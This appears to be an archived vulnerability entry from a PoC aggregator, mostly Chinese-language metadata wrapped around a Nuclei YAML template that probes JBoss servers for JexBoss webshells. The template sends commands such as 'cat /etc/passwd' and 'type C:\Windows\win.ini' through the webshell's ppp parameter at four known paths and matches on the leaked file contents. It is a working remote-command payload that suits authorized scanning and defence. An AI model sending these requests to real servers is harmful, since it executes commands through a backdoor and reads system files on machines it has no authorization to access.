---
title: 'jexboss-backdoor: JexBoss - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: JexBoss
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/backdoor/jexboss-backdoor.yaml
biupoc_url: https://poc.biu.life/ti/Ah1OIO2GjYuGeUYvufwxJYJcqDmv-Yn5gJ2zYqRoP7_CBn0ikx6KAopT4FOz3ztzn_LW5AQp7a4kv3aR5NZTpS_KosoIs9pE
references:
- https://github.com/joaomatosf/jexboss
- https://www.exploit-db.com/exploits/36575
- https://medium.com/@Klasster/exploiting-jboss-for-remote-code-execution-rce-a-step-by-step-practical-walkthrough-85eb606e9cfa
- https://s4e.io/tools/jexboss-remote-code-execution-vulnerability-detection-scanner
- https://www.acunetix.com/vulnerabilities/web/jboss-application-server-httpserverilservlet-java-remote-code-execution/
- https://github.com/projectdiscovery/nuclei-templates/issues/3236
- https://github.com/bibortone/Jexboss/blob/master/jexboss.py
- https://access.redhat.com/solutions/2205341
---

# jexboss-backdoor: JexBoss - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Ah1OIO2GjYuGeUYvufwxJYJcqDmv-Yn5gJ2zYqRoP7_CBn0ikx6KAopT4FOz3ztzn_LW5AQp7a4kv3aR5NZTpS_KosoIs9pE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：JexBoss
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

JexBoss is susceptible to remote code execution via the webshell. An attacker can execute malware, obtain sensitive information, modify data, and/or gain full control over a compromised system without entering necessary credentials.

## PoC

```yaml
id: jexboss-backdoor

info:
  name: JexBoss - Remote Code Execution
  author: UnkL4b
  severity: critical
  description: JexBoss is susceptible to remote code execution via the webshell. An attacker can execute malware, obtain sensitive information, modify data, and/or gain full control over a compromised system without entering necessary credentials.
  reference:
    - https://us-cert.cisa.gov/ncas/analysis-reports/AR18-312A
    - https://github.com/joaomatosf/jexboss
  metadata:
    verified: true
    max-request: 8
  tags: backdoor,jboss,rce,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/jexws/jexws.jsp?ppp={{url_encode('{{command}}')}}"
      - "{{BaseURL}}/jexws4/jexws4.jsp?ppp={{url_encode('{{command}}')}}"
      - "{{BaseURL}}/jexinv4/jexinv4.jsp?ppp={{url_encode('{{command}}')}}"
      - "{{BaseURL}}/jbossass/jbossass.jsp?ppp={{url_encode('{{command}}')}}"

    payloads:
      command:
        - "cat /etc/passwd"
        - "type C:\\/Windows\\/win.ini"
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "root:.*:0:0:"
          - "\\[(font|extension|file)s\\]"
        condition: or

      - type: word
        part: header
        words:
          - "X-Powered-By: Servlet"
# digest: 4b0a00483046022100e8da5572d70996504225248e8dd7fa2e93676ae568cdba0d61c94d3d9fe4c2a2022100adaaf282cf41bb170bd53dfd35a67cbb7c8df294d9ba87cd27353e5bd24ec54a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_jexboss-backdoor-jexboss-remote-code-execution.yaml`](../../pocs/2025/2025_jexboss-backdoor-jexboss-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/backdoor/jexboss-backdoor.yaml
- https://github.com/joaomatosf/jexboss
- https://www.exploit-db.com/exploits/36575
- https://medium.com/@Klasster/exploiting-jboss-for-remote-code-execution-rce-a-step-by-step-practical-walkthrough-85eb606e9cfa
- https://s4e.io/tools/jexboss-remote-code-execution-vulnerability-detection-scanner
- https://www.acunetix.com/vulnerabilities/web/jboss-application-server-httpserverilservlet-java-remote-code-execution/
- https://github.com/projectdiscovery/nuclei-templates/issues/3236
- https://github.com/bibortone/Jexboss/blob/master/jexboss.py
- https://access.redhat.com/solutions/2205341
